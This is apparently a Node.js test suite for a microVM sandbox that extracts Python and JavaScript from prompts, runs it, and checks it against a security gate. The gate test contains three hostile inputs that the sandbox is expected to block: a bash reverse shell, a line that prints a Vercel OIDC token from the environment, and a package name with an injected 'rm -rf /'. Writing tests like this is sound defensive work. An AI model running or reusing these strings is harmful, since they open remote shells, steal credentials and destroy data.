import { describe, it } from "node:test";
import assert from "node:assert/strict";
import {
  evaluateSandboxSecurityGate,
  extractArbitraryCodeWorkload,
  executeArbitraryCodeInMicroVm,
  formatMicroVmExecutionReport,
} from "./noctis-microvm-sandbox.server.ts";

describe("NOCTIS-MICROVM-001 Arbitrary Code & Python Sandbox Engine", () => {
  it("extracts arbitrary fenced Python workload with pip package request", () => {
    const prompt = [
      "Please pip install sympy and run this python code in the sandbox:",
      "```python",
      "import math",
      "print(math.factorial(10))",
      "```",
    ].join("\n");

    const workload = extractArbitraryCodeWorkload(prompt);
    assert.ok(workload, "Expected workload to be extracted");
    assert.equal(workload.language, "python");
    assert.equal(workload.packageManager, "pip");
    assert.deepEqual(workload.packages, ["sympy"]);
    assert.equal(workload.networkMode, "package-registries-only");
    assert.match(workload.code, /math\.factorial\(10\)/);
  });

  it("extracts /sandbox slash command and sets deny-all network policy by default", () => {
    const workload = extractArbitraryCodeWorkload("/sandbox js console.log(6 * 7)");
    assert.ok(workload);
    assert.equal(workload.language, "javascript");
    assert.equal(workload.networkMode, "deny-all");
    assert.equal(workload.code, "console.log(6 * 7)");
  });

  it("blocks reverse shells, credential harvesting, and invalid package names", () => {
    assert.equal(evaluateSandboxSecurityGate("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1").allowed, false);
    assert.equal(evaluateSandboxSecurityGate("import os; print(os.environ['VERCEL_OIDC_TOKEN'])").allowed, false);
    assert.equal(evaluateSandboxSecurityGate("print(1)", ["numpy;rm -rf /"]).allowed, false);
    assert.equal(evaluateSandboxSecurityGate("print(sum(range(101)))", ["numpy"]).allowed, true);
  });

  it("executes arbitrary Python and JavaScript code and captures real stdout and SHA-256", async () => {
    const pyWorkload = extractArbitraryCodeWorkload(
      "Run this python code in sandbox:\n```python\nprint(sum(i*i for i in range(1, 11)))\n```",
    );
    assert.ok(pyWorkload);
    const pyRes = await executeArbitraryCodeInMicroVm(pyWorkload);
    assert.equal(pyRes.exitCode, 0);
    assert.equal(pyRes.stdout, "385");
    assert.equal(pyRes.codeSha256.length, 64);

    const jsWorkload = extractArbitraryCodeWorkload(
      "/run js const fib=(n)=>n<2?n:fib(n-1)+fib(n-2); console.log(fib(12));",
    );
    assert.ok(jsWorkload);
    const jsRes = await executeArbitraryCodeInMicroVm(jsWorkload);
    assert.equal(jsRes.exitCode, 0);
    assert.equal(jsRes.stdout, "144");

    const md = formatMicroVmExecutionReport(pyWorkload, pyRes);
    assert.match(md, /NOCTIS-MICROVM-001/);
    assert.match(md, /385/);
  });
});
